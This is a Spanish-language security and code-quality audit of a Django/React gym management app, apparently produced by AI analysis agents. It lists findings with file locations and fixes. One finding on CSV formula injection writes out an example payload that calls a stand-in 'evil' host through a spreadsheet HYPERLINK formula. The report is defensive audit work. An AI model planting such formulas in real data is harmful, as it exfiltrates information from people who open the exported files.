# GymFlow — Auditoría técnica integral (2026-07-08)

**Alcance:** backend (Django 5.2 + DRF, 138 archivos / ~5.9k LOC en `apps/`) + frontend (React 19 + TS + Vite, 54 archivos / ~7.7k LOC). Método: 4 agentes de análisis en paralelo (backend security OWASP, backend perf/arquitectura, frontend calidad/perf, frontend UX/a11y).

Nota: la auditoría previa (`AUDITORIA.md`, 2026-07-03) está resuelta al 100% — verificado en código, no repetida aquí salvo confirmación puntual.

---

## Crítico (arreglar ya)

| # | Hallazgo | Archivo | Problema | Fix |
|---|----------|---------|----------|-----|
| C1 | Cache de dashboard por-proceso con 2 workers | `config/settings/production.py:80-85`, `render.yaml:17` | `LocMemCache` + `gunicorn --workers 2`: un worker invalida cache, el otro sigue sirviendo datos viejos hasta 60s. Afecta a todos los tenants. | Cambiar a `django-redis` (ya hay `REDIS_URL` en env, sin uso real) |
| C2 | Bug real de errores vacíos en Clientes | `frontend/src/pages/ClientsPage.tsx:29-32` (`extractError`) | Lee `data.error` (que backend siempre manda como booleano `true`) antes que `data.detail`. En `ImportModal`, `DeleteClientModal`, `DeleteAllModal` el mensaje de error queda visualmente vacío ante cualquier fallo del backend — el usuario no sabe qué pasó. | Reemplazar por `parseApiError` de `lib/apiErrors.ts`, ya correcto y usado en el resto de la app |
| C3 | Tasks de Celery vacías, infra contratada sin uso | `apps/{dashboard,memberships,notifications,payments}/tasks.py` | Archivos solo con `import shared_task`, sin ninguna task real; no existe `config/celery.py`. `.coveragerc` excluye `tasks.py`, ocultando que están vacíos. Emails se mandan síncrono y bloqueante en request. Todo lo "programado" corre por cron de Render + management commands, no Celery. Redis pagado sin función. | Decidir: o se borra Celery del stack (env, requirements, docs) o se implementa de verdad para emails/notificaciones |

## Alto impacto

| # | Hallazgo | Archivo | Problema | Fix |
|---|----------|---------|----------|-----|
| A0 | **Inyección de fórmulas CSV (OWASP)** | `apps/clients/views.py:113-136`, `apps/payments/views.py:102-121` | Campos de texto libre (`first_name`, `notes`, `reference`) se escriben en el CSV export sin neutralizar `=`,`+`,`-`,`@`. Un cliente o trainer puede meter `=HYPERLINK("http://evil/steal","x")` en un nombre/nota; al admin abrirlo en Excel se ejecuta como fórmula (exfiltración/DDE). Cruza confianza cliente→admin, es explotable hoy. | Anteponer `'` a valores que empiecen con `=+-@` antes de `writer.writerow(...)` |
| A1 | Falta índice compuesto en queries más frecuentes | Modelos `Client`/`Payment`/`Membership` | Ningún modelo define `Meta.indexes` salvo `deleted_at` en `core/models.py:13`. `(gym, status, created_at)` es el patrón de query de todo `DashboardService` y no está indexado. Crece mal con más tenants/datos. | `models.Index(fields=["gym", "status", "created_at"])` |
| A2 | Import masivo de Excel sin bulk operations | `apps/clients/views.py:301-460` (`ClientImportView`) | Hasta 5000 filas, cada una dispara `get_or_create` + `.exists()` + `.create()`/`.update()` sueltos. Import de gimnasio grande = miles de queries. | `bulk_create`/`bulk_update` por lotes |
| A3 | Tabla de Planes rota en móvil | `frontend/src/pages/MembershipsPage.tsx:62-70` | Única tabla sin `hidden sm:table-cell` (Clientes/Pagos/Equipo ya lo tienen). 5 columnas se aprietan en pantalla chica. | Replicar patrón responsive ya usado en otras tablas |
| A4 | Labels de formulario sin asociar (a11y) | `GymsPage.tsx`, `ClientFormPage.tsx`, `PlanModal.tsx`, `AssignMembershipModal.tsx`, `LoginPage.tsx` | `<label>` hermano de `<input>` sin `htmlFor`/`id` (los componentes `Input`/`Select` del sistema sí lo hacen bien con `useId`). Lector de pantalla no asocia etiqueta-campo. | Usar `Input`/`Select` compartidos en vez de markup manual |
| A5 | Sin página 404 ni aviso de sesión expirada | `App.tsx:78`, `api/axios.ts:40-43` | Ruta inválida redirige en silencio a `/dashboard`; al expirar el token, `forceLogout` manda a `/login` sin ningún toast — usuario sin contexto de qué pasó | Página 404 real + toast "tu sesión expiró" antes del redirect |
| A6 | Sin monitoring/error tracking en frontend | `ErrorBoundary.tsx:24` | Comentario dice "en producción Sentry lo capturaría" pero no está integrado, pese a que el backend sí tiene Sentry. Errores de render en producción son invisibles. | Integrar `@sentry/react` |

## Medio impacto

**Backend — seguridad**
- Zip-bomb en import de Excel (`apps/clients/views.py:272-278`): `openpyxl.load_workbook` descomprime el `.xlsx` en memoria antes de validar `MAX_ROWS`; el límite de 5MB en disco no acota tamaño descomprimido → DoS con archivo pequeño de alta compresión. Fix: acotar ratio de compresión o memoria/tiempo del parseo.
- `CulqiWebhookView` (`apps/billing/views.py:104-115`) `AllowAny` sin verificar firma — hoy solo loguea (sin riesgo real), pero bloqueante antes de activar renovación automática real sobre el payload.

**Backend — otros**
- Exportación CSV duplicada casi idéntica en `clients/views.py:96-137` y `payments/views.py:88-122` → extraer helper común `core/csv_export.py`.
- Validación de teléfono solo en `clients/serializers.py:55-63`; `Gym.phone`/`User.phone` no la aplican pese a ser mismo dominio → validador compartido en `core`.
- Patrón "service" inconsistente: clases estáticas en dashboard/attendance/payments/memberships, funciones sueltas en clients/billing/notifications, y ningún service en gyms/users (onboarding/reset password directo en `apps/gyms/views.py:89-185`) → estandarizar un solo patrón.
- `CulqiWebhookView` (`apps/billing/views.py:104-114`) es `AllowAny` y no verifica firma del webhook — hoy solo loguea (sin riesgo real porque no cambia estado), pero es deuda que hay que resolver antes de activar cobro recurrente real.
- `apps/billing` tiene solo 1 archivo de test vs 3-4 del resto de apps.

**Frontend**
- Formateo de fecha reimplementado a mano en 7 archivos (`toLocaleDateString("es-PE", ...)`) en vez de extraer `formatDate`/`formatDateTime` a `lib/utils.ts`.
- Patrón "badge de días restantes" + modal de pago repetido casi igual en `AlertsPanel.tsx`, `ExpiringWidget.tsx`, `ExpiringMembershipsPage.tsx` → candidato a hook `usePaymentModal`.
- 3 modales de `ClientsPage.tsx` usan `useState` a mano para loading/error en vez de `useMutation` (patrón del resto de la app) → pierden invalidación de caché consistente.
- Sin `"strict": true` en ningún `tsconfig*.json` → no fuerza null-checks pese a buena disciplina manual.
- Páginas de +300 líneas que mezclan vista + modales/formularios: `ClientsPage` (627), `GymsPage` (618), `DashboardPage` (543), `AttendancePage` (455), `ClientFormPage` (421), `StaffPage` (371) → dividir.
- Ningún `<h1>` en pantallas autenticadas (`PageHeader`/`DashHeader` usan `<h2>`) → rompe navegación por encabezados de lectores de pantalla.
- Combobox de búsqueda de cliente en Asistencia sin patrón ARIA (`role="combobox"`, `aria-expanded`) → solo clic/Tab, sin flechas.
- Touch targets <44px en botones de ícono (Topbar, StaffPage, MembershipsPage, CashReportPage, AlertsPanel).
- Formularios ad-hoc con `focus:ring-blue-500` en vez del `focus:ring-slate-900/15` del sistema "Tinta & Papel" → inconsistencia visual.
- Listados sin botón "Reintentar" en estado de error pese a usar React Query (refetch trivial): Clientes, Pagos, Equipo, Planes, Gimnasios, Caja.
- `vite.config.ts` sin `manualChunks` → vendor y código propio en un solo chunk, sin cacheo independiente entre deploys.
- Token JWT + refresh en `localStorage` vía `zustand/persist` → expuesto ante XSS (interceptor de refresh sí está bien hecho: cola de requests, rotación).
- "S/" hardcodeado en `DashboardPage.tsx`/`CashReportPage.tsx` aunque `MembershipsPage` ya usa `CURRENCY_SYMBOL` dinámico → puede mostrar montos USD etiquetados como soles.

## Bajo impacto / cosmético

- `TokenRefreshView` (`apps/users/auth_urls.py:8`) usa `AnonRateThrottle` genérico (100/h) en vez de scope `login` dedicado — inconsistente con el resto del hardening anti-fuerza-bruta, impacto acotado.
- `GymViewSet.get_permissions` en list/retrieve (`apps/gyms/views.py:64-68`) solo exige `IsAuthenticated` sin restricción de rol explícita; mitigado porque `get_queryset` filtra por `gym_id` y el rol `client` no se usa aún — deuda si se activa portal de autoservicio.
- `Modal.tsx` no bloquea scroll del `body` de fondo.
- Toasts se autodescartan a 3.5s fijos sin pausa al hover/foco (WCAG 2.2.1).
- `Avatar.tsx` usa `alt={initials}` redundante junto al nombre visible.
- `gym_id` construido a mano en query params de `ClientsPage.tsx` — código muerto, el interceptor de `axios.ts` ya lo inyecta.
- Tipos de API tipados a mano sin generación desde OpenAPI (`drf-spectacular` ya está instalado en backend pero no se usa para generar tipos del frontend) → riesgo de desincronización silenciosa, causa raíz de C2.

## Confirmado en buen estado (no tocar)

- Aislamiento multi-tenant: `GymScopedMixin` (`core/mixins.py`) resuelve `gym_id` desde el JWT firmado (nunca del body) en las 8 apps; superadmin sin gym seleccionado ve vacío, no mezcla de datos — sin IDOR cruzando tenant, confirmado por agente OWASP dedicado.
- `DEFAULT_PERMISSION_CLASSES = IsAuthenticated` global en DRF — seguro por defecto.
- Headers de producción: `SECURE_SSL_REDIRECT`, `HSTS` (1 año + subdominios + preload), `SESSION/CSRF_COOKIE_SECURE`, `SECURE_CONTENT_TYPE_NOSNIFF` — todos correctos.
- Sin secretos hardcodeados; `render.yaml` usa `sync:false`/`generateValue` para todos los secretos reales.
- Mass assignment bloqueado en `ClientSerializer`/`PaymentSerializer`/`MembershipSerializer` (`gym`/`role` protegidos); `StaffSerializer.validate_role` impide auto-escalar a superadmin.
- Sin `.raw()`/`.extra()`/`eval`/`pickle` en todo el código backend.
- Subida de fotos usa nombre `uuid4` (sin path traversal), valida tipo/tamaño (5MB) con Pillow.
- Rutas de password-reset y auto-registro público removidas limpiamente en pentest previo — sin código muerto alcanzable.
- Dependencias al día, CVEs conocidos (Django, simplejwt, Pillow, requests) documentados y parchados en `requirements/`.
- N+1 ya resuelto en listados principales (`Prefetch`/`select_related`/`Subquery` en Client/Payment/Attendance/Gym).
- `TruncMonth` y caché de `get_platform_stats` — el hallazgo de auditoría previa ya está corregido.
- Cobertura de tests 82% (umbral 70%), code-splitting por ruta ya implementado, paginación DRF con límites correctos.

---

## Sobre "reducir tokens/contexto"

No hay `CLAUDE.md` en el repo (nada se auto-carga en cada sesión de agente — bien). `EXPERTO-WEB.md` (144 líneas) es un doc genérico de diseño web sin relación directa con GymFlow; si algún flujo lo referencia como contexto de agente, es candidato a recortar o mover fuera del root. El resto de docs (`ARCHITECTURE`, `DATABASE`, `ONBOARDING`, `TASKS_MVP`) son razonables en tamaño. La oportunidad real de "menos tokens" está del lado de payload/runtime, ya cubierta arriba: exportar tipos desde `drf-spectacular` en vez de mantenerlos a mano (menos desincronización = menos idas y vueltas de debug), y `manualChunks` en Vite (menos JS transferido por deploy).

